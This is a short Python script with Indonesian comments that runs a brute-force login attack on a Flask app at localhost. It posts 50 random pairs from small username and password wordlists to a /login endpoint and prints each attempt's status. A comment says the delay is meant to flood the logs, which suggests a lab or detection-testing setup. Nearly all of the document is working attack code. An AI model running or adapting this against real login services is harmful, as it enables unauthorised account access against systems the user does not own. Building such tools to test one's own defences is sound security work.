import requests
import time
import random

# Target: Aplikasi Flask yang berjalan di localhost
url = "http://127.0.0.1:5000/login"

# Wordlist sederhana (Kombinasi User & Password)
usernames = ["admin", "root", "user1", "boss", "administrator"]
passwords = ["123456", "password", "admin123", "rahasia", "qwerty"]

print("=== 💀 MEMULAI SERANGAN BRUTE FORCE 💀 ===")
print(f"Target: {url}")

# Melakukan looping serangan sebanyak 50 kali request
for i in range(50):
    user = random.choice(usernames)
    pwd = random.choice(passwords)
    
    data = {"username": user, "password": pwd}
    
    try:
        # Mengirim Request POST (Login)
        response = requests.post(url, json=data)
        
        # Menampilkan output ke terminal
        print(f"[{i+1}] Menyerang user: {user} | Password: {pwd} | Status: {response.status_code}")
    except Exception as e:
        print(f"Error connect: {e}")
    
    # Jeda sangat singkat (0.1 detik) agar log membanjir cepat tapi tidak crash
    time.sleep(0.1)

print("=== ✅ SERANGAN SELESAI ===")
